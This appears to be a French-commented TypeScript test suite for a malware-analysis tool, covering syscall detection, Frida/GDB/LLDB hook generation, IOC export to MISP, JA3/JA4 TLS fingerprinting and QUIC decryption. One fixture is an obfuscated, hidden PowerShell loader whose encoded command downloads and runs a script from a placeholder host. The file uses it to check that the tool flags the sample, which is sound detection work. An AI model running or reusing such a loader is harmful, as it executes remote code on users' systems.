// Comportement et réseau (2.4) : appels système directs (tables officielles), scripts d'observation (Frida, GDB, LLDB),
// explication en clair, export MISP, empreintes TLS (JA3, JA3S, JA4 ; vecteurs publiés) et QUIC (RFC 9001).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { existsSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { call, data, text, put, home, elf32, elf64, miniDex, cat, u16, u32, u16b, u32b } from './helpers.ts';
import { parseHello, ja3, ja4, quicInitialKeys, quicInitial, cryptoFrames, isGrease } from '../src/formats/pcap.ts';

const hex = (s: string) => Buffer.from(s.replace(/\s/g, ''), 'hex');

test('syscalls : x86-64, arm64 et MIPS o32 nommés d’après les tables du noyau', async () => {
  // mov eax, 59 ; syscall (execve) ; xor eax, eax ; syscall (read) ; ret
  const x64 = await data('syscalls', { target: put('sys/x64.elf', elf64(62, hex('b83b000000 0f05 31c0 0f05 c3'), { syms: { main: 0 } })) });
  assert.match(x64.systeme, /Linux x86-64/);
  const names = x64.liste.map((r: any) => `${r.appel}=${r.numero}`).sort();
  assert.deepEqual(names, ['execve=59', 'read=0']);
  assert.ok(x64.a_surveiller.some((s: string) => s.startsWith('execve')));
  // mov x8, #221 ; svc #0 ; ret
  const a64 = await data('syscalls', { target: put('sys/a64.elf', elf64(183, hex('a81b80d2 010000d4 c0035fd6'), { syms: { main: 0 } })) });
  assert.deepEqual(a64.liste.map((r: any) => `${r.appel}=${r.numero}`), ['execve=221']);
  // li v0, 4011 ; syscall ; jr ra ; nop (o32 : numéros à partir de 4000)
  const mips = await data('syscalls', { target: put('sys/mips.elf', elf32([{ name: '.text', addr: 0x1000, data: hex('ab0f0224 0c000000 0800e003 00000000'), x: true }], { machine: 8, type: 2, syms: { main: 0x1000 } })) });
  assert.deepEqual(mips.liste.map((r: any) => `${r.appel}=${r.numero}`), ['execve=4011']);
  // Sans appel direct : dit, pas inventé
  const none = await data('syscalls', { target: put('sys/none.elf', elf64(62, hex('31c0c3'), { syms: { main: 0 } })) });
  assert.match(String(none.appels), /aucun appel système direct/);
});

test('hooks : Frida, GDB et LLDB pour le natif, Frida pour les méthodes Java, écriture sans écrasement', async () => {
  const f = put('hooks/prog.elf', elf64(62, hex('b83b000000 0f05 c3 31c0 c3'), { syms: { main: 0, helper: 8 } }));
  const fr = await text('hooks', { target: f, at: ['main', 'helper'] });
  assert.match(fr, /Interceptor\.attach/); assert.match(fr, /main/); assert.match(fr, /helper/);
  assert.match(await text('hooks', { target: f, at: ['main'], format: 'gdb' }), /gdb\.Breakpoint/);
  assert.match(await text('hooks', { target: f, at: ['main'], format: 'lldb' }), /breakpoint set --shlib .* --address 0x[0-9a-f]+ --auto-continue true/);
  const dex = put('hooks/classes.dex', miniDex('Lcom/demo/Net;', [['send', ['Ljava/lang/String;', 'I', '[B'], 'Z']]));
  const jv = await text('hooks', { target: dex, at: ['com.demo.Net'] });
  assert.match(jv, /Java\.perform/); assert.match(jv, /hook\("com\.demo\.Net", "send", \["java\.lang\.String","int","\[B"\]\)/);
  await assert.rejects(() => data('hooks', { target: dex, at: ['com.demo.Net'], format: 'gdb' }), /Frida/);
  const out = join(home, 'hooks-out.js'), w = await data('hooks', { target: f, at: ['main'], out });
  assert.equal(w.fonctions, 1); assert.ok(existsSync(out)); assert.match(readFileSync(out, 'utf8'), /Interceptor/);
  await assert.rejects(() => data('hooks', { target: f, at: ['main'], out }), /existe déjà/);
});

test('explain : niveau d’attention en mots simples, avec ses raisons', async () => {
  const loader = put('explain/loader.ps1', "$a = 'pow' + 'ers' + 'hell'\n& $a -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AcwB0AGEAZwBlADMALgBlAHgAYQBtAHAAbABlAC4AdABvAHAALwBwAC4AcABzADEAJwApAA==\n");
  const e = await data('explain', { target: loader });
  assert.notEqual(e.niveau, 'faible', JSON.stringify(e));
  assert.ok(e.indices.length > 0);
  const plain = await data('explain', { target: put('explain/notes.txt', 'Liste de courses : pain, lait, oeufs.\n') });
  assert.equal(plain.niveau, 'faible');
});

test('iocs : export MISP (types, to_ids, empreintes du fichier) et domaines de pays délégués seulement', async () => {
  const f = put('iocs/sample.txt', 'connect http://update.evil-shop.de/a.php then 45.155.205.233:8443 ; mutex Global\\RvxMtx ; pay bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq ; CVE-2024-3094 ; junk S8G.xt\n');
  const t = JSON.parse((await call('iocs', { target: f, format: 'misp' })).text), ev = t.Event, by = (ty: string) => ev.Attribute.filter((a: any) => a.type === ty);
  assert.equal(ev.published, false); assert.equal(ev.distribution, '0'); assert.match(ev.info, /sample\.txt/);
  assert.equal(by('url')[0].value, 'http://update.evil-shop.de/a.php'); assert.equal(by('url')[0].to_ids, true);
  assert.equal(by('ip-dst|port')[0].value, '45.155.205.233|8443');
  assert.equal(by('mutex')[0].value, 'Global\\RvxMtx', 'nom sans espace finale');
  const tbl = await data('iocs', { target: f });
  assert.ok(Object.values(tbl).filter(Array.isArray).flat().every((q: any) => q.occurrences === 1), 'chaque valeur présente une fois, comptée une fois');
  assert.equal(by('vulnerability')[0].value, 'CVE-2024-3094'); assert.equal(by('vulnerability')[0].to_ids, false);
  assert.match(by('filename|sha256')[0].value, /^sample\.txt\|[0-9a-f]{64}$/);
  assert.ok(ev.Attribute.every((a: any) => /^[0-9a-f-]{36}$/.test(a.uuid) && a.comment));
  const doms = (await data('iocs', { target: f })).domaine?.map((q: any) => q.valeur) ?? [];
  assert.ok(doms.includes('update.evil-shop.de') && !doms.some((d: string) => /\.xt$/i.test(d)), JSON.stringify(doms));
});

// ───── TLS : vecteurs publiés (spécification JA4 de FoxIO, README de JA3) ─────
const ext = (t: number, body: Buffer) => cat(u16b(t), u16b(body.length), body);
const list16 = (l: number[]) => { const b = Buffer.concat(l.map(u16b)); return cat(u16b(b.length), b); };
function hello(type: 1 | 2, o: { legacy?: number; ciphers: number[]; exts: Buffer[] }): Buffer {
  const cs = Buffer.concat(o.ciphers.map(u16b)), ex = Buffer.concat(o.exts);
  const body = type === 1 ? cat(u16b(o.legacy ?? 0x0303), Buffer.alloc(32, 7), [0], u16b(cs.length), cs, [1, 0], u16b(ex.length), ex) : cat(u16b(o.legacy ?? 0x0303), Buffer.alloc(32, 9), [0], cs.subarray(0, 2), [0], u16b(ex.length), ex);
  return cat([type, body.length >> 16, (body.length >> 8) & 255, body.length & 255], body);
}
const CIPHERS = [0x1301, 0x1302, 0x1303, 0xc02b, 0xc02f, 0xc02c, 0xc030, 0xcca9, 0xcca8, 0xc013, 0xc014, 0x009c, 0x009d, 0x002f, 0x0035];
const ORDER = [0x001b, 0x0000, 0x0033, 0x0010, 0x4469, 0x0017, 0x002d, 0x000d, 0x0005, 0x0023, 0x0012, 0x002b, 0xff01, 0x000b, 0x000a, 0x0015];
const SIGS = [0x0403, 0x0804, 0x0401, 0x0503, 0x0805, 0x0501, 0x0806, 0x0601];
const extBody = (t: number) => (t === 0 ? cat(u16b(14), [0], u16b(11), 'example.com') : t === 0x10 ? cat(u16b(3), [2], 'h2') : t === 0x2b ? Buffer.from([4, 0x03, 0x04, 0x03, 0x03]) : t === 0x0d ? list16(SIGS) : t === 0x0a ? list16([0x001d, 0x0017]) : t === 0x0b ? Buffer.from([1, 0]) : Buffer.alloc(0));
const SPEC_HELLO = hello(1, { ciphers: [0x0a0a, ...CIPHERS], exts: [ext(0x1a1a, Buffer.alloc(0)), ...ORDER.map((t) => ext(t, extBody(t)))] });

test('JA4 et JA3 : exemples de leurs spécifications, GREASE ignoré, règles de l’ALPN', () => {
  assert.ok(isGrease(0x0a0a) && isGrease(0xfafa) && !isGrease(0x0a1a) && !isGrease(0x1301));
  const h = parseHello(SPEC_HELLO)!, r = ja4(h);
  assert.equal(r.ja4, 't13d1516h2_8daaf6152771_e5627efa2ab1');
  assert.equal(r.raw.split('_')[1], '002f,0035,009c,009d,1301,1302,1303,c013,c014,c02b,c02c,c02f,c030,cca8,cca9');
  assert.equal(ja4({ ...h, sigs: [] }).ja4.split('_')[2], '6d807ffa2a79');
  assert.equal(ja4({ ...h, ciphers: [], exts: [] }).ja4, 't13i0000h2_000000000000_000000000000');
  const alpn = (b: number[]) => ja4({ ...h, alpn: [Buffer.from(b)] }).ja4.slice(8, 10);
  for (const [b, e] of [[[0xab], 'ab'], [[0x20], '20'], [[0xab, 0xcd], 'ad'], [[0x20, 0x61], '21'], [[0x30, 0xab], '3b'], [[0x61, 0x20], '60'], [[0x30, 0x31, 0xab, 0xcd], '3d'], [[0x30, 0xab, 0xcd, 0x31], '01']] as [number[], string][]) assert.equal(alpn(b), e);
  assert.equal(ja4({ ...h, alpn: [] }).ja4.slice(8, 10), '00');
  const s = '769,47-53-5-10-49161-49162-49171-49172-50-56-19-4,0-10-11,23-24-25,0';
  const j = ja3(parseHello(hello(1, { legacy: 769, ciphers: [47, 53, 5, 10, 49161, 49162, 49171, 49172, 50, 56, 19, 4], exts: [ext(0, extBody(0)), ext(10, list16([23, 24, 25])), ext(11, Buffer.from([1, 0]))] }))!);
  assert.equal(j.text, s); assert.equal(j.hash, 'ada70206e40642a3e4461f35503241d5');
});

// Capture : ClientHello coupé en deux segments TCP arrivés dans le désordre, ServerHello ; un Initial QUIC (RFC 9001 A.2)
const RFC9001_CLIENT_INITIAL = `c000000001088394c8f03e5157080000449e7b9aec34d1b1c98dd7689fb8ec11d242b123dc9bd8bab936b47d92ec356c0bab7df5976d27cd449f63300099f3991c260ec4c60d17b31f8429157bb35a12
82a643a8d2262cad67500cadb8e7378c8eb7539ec4d4905fed1bee1fc8aafba17c750e2c7ace01e6005f80fcb7df621230c83711b39343fa028cea7f7fb5ff89eac2308249a02252155e2347b63d58c5
457afd84d05dfffdb20392844ae812154682e9cf012f9021a6f0be17ddd0c2084dce25ff9b06cde535d0f920a2db1bf362c23e596d11a4f5a6cf3948838a3aec4e15daf8500a6ef69ec4e3feb6b1d98e
610ac8b7ec3faf6ad760b7bad1db4ba3485e8a94dc250ae3fdb41ed15fb6a8e5eba0fc3dd60bc8e30c5c4287e53805db059ae0648db2f64264ed5e39be2e20d82df566da8dd5998ccabdae053060ae6c
7b4378e846d29f37ed7b4ea9ec5d82e7961b7f25a9323851f681d582363aa5f89937f5a67258bf63ad6f1a0b1d96dbd4faddfcefc5266ba6611722395c906556be52afe3f565636ad1b17d508b73d874
3eeb524be22b3dcbc2c7468d54119c7468449a13d8e3b95811a198f3491de3e7fe942b330407abf82a4ed7c1b311663ac69890f4157015853d91e923037c227a33cdd5ec281ca3f79c44546b9d90ca00
f064c99e3dd97911d39fe9c5d0b23a229a234cb36186c4819e8b9c5927726632291d6a418211cc2962e20fe47feb3edf330f2c603a9d48c0fcb5699dbfe5896425c5bac4aee82e57a85aaf4e2513e4f0
5796b07ba2ee47d80506f8d2c25e50fd14de71e6c418559302f939b0e1abd576f279c4b2e0feb85c1f28ff18f58891ffef132eef2fa09346aee33c28eb130ff28f5b766953334113211996d20011a198
e3fc433f9f2541010ae17c1bf202580f6047472fb36857fe843b19f5984009ddc324044e847a4f4a0ab34f719595de37252d6235365e9b84392b061085349d73203a4a13e96f5432ec0fd4a1ee65accd
d5e3904df54c1da510b0ff20dcc0c77fcb2c0e0eb605cb0504db87632cf3d8b4dae6e705769d1de354270123cb11450efc60ac47683d7b8d0f811365565fd98c4c8eb936bcab8d069fc33bd801b03ade
a2e1fbc5aa463d08ca19896d2bf59a071b851e6c239052172f296bfb5e72404790a2181014f3b94a4e97d117b438130368cc39dbb2d198065ae3986547926cd2162f40a29f0c3c8745c0f50fba3852e5
66d44575c29d39a03f0cda721984b6f440591f355e12d439ff150aab7613499dbd49adabc8676eef023b15b65bfc5ca06948109f23f350db82123535eb8a7433bdabcb909271a6ecbcb58b936a88cd4e
8f2e6ff5800175f113253d8fa9ca8885c2f552e657dc603f252e1a8e308f76f0be79e2fb8f5d5fbbe2e30ecadd220723c8c0aea8078cdfcb3868263ff8f0940054da48781893a7e49ad5aff4af300cd8
04a6b6279ab3ff3afb64491c85194aab760d58a606654f9f4400e8b38591356fbf6425aca26dc85244259ff2b19c41b9f96f3ca9ec1dde434da7d2d392b905ddf3d1f9af93d1af5950bd493f5aa731b4
056df31bd267b6b90a079831aaf579be0a39013137aac6d404f518cfd46840647e78bfe706ca4cf5e9c5453e9f7cfd2b8b4c8d169a44e55c88d4a9a7f9474241e221af44860018ab0856972e194cd934`;
const ip4 = (s: string) => Buffer.from(s.split('.').map(Number));
const tcp = (src: string, sp: number, dst: string, dp: number, seq: number, pl: Buffer) => { const th = cat(u16b(sp), u16b(dp), u32b(seq), u32b(0), [0x50, 0x18], u16b(65535), u16b(0), u16b(0)); return cat(Buffer.alloc(12, 1), [8, 0], [0x45, 0], u16b(40 + pl.length), u16b(0), u16b(0), [64, 6], u16b(0), ip4(src), ip4(dst), th, pl); };
const udp = (src: string, sp: number, dst: string, dp: number, pl: Buffer) => cat(Buffer.alloc(12, 1), [8, 0], [0x45, 0], u16b(28 + pl.length), u16b(0), u16b(0), [64, 17], u16b(0), ip4(src), ip4(dst), u16b(sp), u16b(dp), u16b(8 + pl.length), u16b(0), pl);
const pcap = (pkts: Buffer[]) => cat(u32(0xa1b2c3d4), u16(2), u16(4), u32(0), u32(0), u32(65535), u32(1), ...pkts.flatMap((p, i) => [u32(1700000000 + i), u32(0), u32(p.length), u32(p.length), p]));

test('QUIC : clés et déchiffrement d’un Initial selon la RFC 9001 (annexe A)', () => {
  const k = quicInitialKeys(hex('8394c8f03e515708'))!;
  assert.equal(k.key.toString('hex'), '1f369613dd76d5467730efcbe3b1a22d'); assert.equal(k.iv.toString('hex'), 'fa044b2f42a3fd3b46fb255c'); assert.equal(k.hp.toString('hex'), '9f50449e04a0e810283a1e9933adedd2');
  const s = quicInitialKeys(hex('8394c8f03e515708'), 1, true)!;
  assert.equal(s.key.toString('hex'), 'cf3a5331653c364c88f0f379b6067e37');
  const q = quicInitial(hex(RFC9001_CLIENT_INITIAL), (d, v) => quicInitialKeys(d, v))!;
  assert.equal(q.size, 1200);
  assert.equal(q.payload!.subarray(0, 8).toString('hex'), '060040f1010000ed');
  const h = parseHello(cryptoFrames(q.payload!)[0].data)!;
  assert.equal(h.sni, 'example.com'); assert.equal(ja4(h, 'q').ja4.slice(0, 10), 'q13d0211an');
  // Une altération du paquet fait échouer l'authentification : rien d'inventé
  const bad = hex(RFC9001_CLIENT_INITIAL); bad[100] ^= 1;
  assert.equal(quicInitial(bad, (d, v) => quicInitialKeys(d, v))!.payload, null);
});

test('pcap view=tls : poignée de main réassemblée (segments dans le désordre), JA3/JA3S/JA4, QUIC « q », lectures incomplètes dites', async () => {
  const rec = (m: Buffer) => cat([0x16, 3, 1], u16b(m.length), m), ch = rec(SPEC_HELLO);
  const sh = rec(hello(2, { ciphers: [0x1301], exts: [ext(0x2b, u16b(0x0304)), ext(0x33, cat(u16b(0x1d), u16b(32), Buffer.alloc(32, 3)))] }));
  const bad = hex(RFC9001_CLIENT_INITIAL); bad[300] ^= 0xff;
  // SMTP avec STARTTLS : dialogue en clair, puis la poignée de main sur la même connexion
  const smtpC = Buffer.concat([Buffer.from('EHLO client.example\r\nSTARTTLS\r\n'), ch]), smtpS = Buffer.concat([Buffer.from('220 mx.example ESMTP\r\n250-mx.example\r\n250 STARTTLS\r\n220 2.0.0 Ready to start TLS\r\n'), sh]);
  const p = put('net/tls.pcap', pcap([
    tcp('10.0.0.1', 50000, '10.0.0.2', 443, 1000 + 100, ch.subarray(100)), tcp('10.0.0.1', 50000, '10.0.0.2', 443, 1000, ch.subarray(0, 100)),
    tcp('10.0.0.2', 443, '10.0.0.1', 50000, 5000, sh),
    udp('10.0.0.1', 51000, '10.0.0.3', 443, hex(RFC9001_CLIENT_INITIAL)), udp('10.0.0.1', 52000, '10.0.0.4', 443, bad),
    tcp('10.0.0.1', 50001, '10.0.0.5', 25, 7000, smtpC), tcp('10.0.0.5', 25, '10.0.0.1', 50001, 9000, smtpS),
    // ClientHello dont le second segment manque dans la capture
    tcp('10.0.0.1', 50002, '10.0.0.6', 443, 3000, ch.subarray(0, 100)),
  ]));
  const rows = await data('pcap', { target: p, view: 'tls', raw: true });
  const t = rows.find((r: any) => !r.transport), q = rows.find((r: any) => r.transport === 'QUIC v1'), st = rows.find((r: any) => r.transport === 'TLS après STARTTLS');
  assert.equal(rows.length, 3);
  assert.equal(st.serveur, '10.0.0.5:25'); assert.equal(st.ja4, 't13d1516h2_8daaf6152771_e5627efa2ab1'); assert.equal(st.ja3s_chaine, '771,4865,43-51');
  assert.equal(t.ja4, 't13d1516h2_8daaf6152771_e5627efa2ab1'); assert.equal(t.sni, 'example.com'); assert.equal(t.alpn, 'h2');
  assert.equal(t.version, 'TLS 1.3'); assert.equal(t.suite, 'TLS_AES_128_GCM_SHA256');
  assert.equal(t.ja3s, createHash('md5').update('771,4865,43-51').digest('hex')); assert.equal(t.ja3s_chaine, '771,4865,43-51');
  assert.equal(t.ja3, createHash('md5').update(t.ja3_chaine).digest('hex'));
  assert.equal(q.transport, 'QUIC v1'); assert.equal(q.sni, 'example.com'); assert.match(q.ja4, /^q13d0211an_[0-9a-f]{12}_[0-9a-f]{12}$/); assert.equal(q.ja3, undefined);
  const r = await call('pcap', { target: p, view: 'tls' });
  // group=true : une ligne par empreinte, connexions réunies (le même ClientHello en TLS direct et après STARTTLS)
  const gr = await data('pcap', { target: p, view: 'tls', group: true });
  assert.equal(gr.length, 2);
  assert.deepEqual([gr[0].ja4, gr[0].connexions, gr[0].transport, gr[0].serveurs], ['t13d1516h2_8daaf6152771_e5627efa2ab1', 2, 'TLS, TLS après STARTTLS', 2]);
  assert.equal(gr[0].ja3, t.ja3, 'même ClientHello, même JA3 : une seule valeur');
  // Le QUIC altéré et le ClientHello tronqué : comptés, dits
  assert.ok(r.limits.some((l: string) => /^2 connexion\(s\) au ClientHello incomplet/.test(l)), JSON.stringify(r.limits));
});
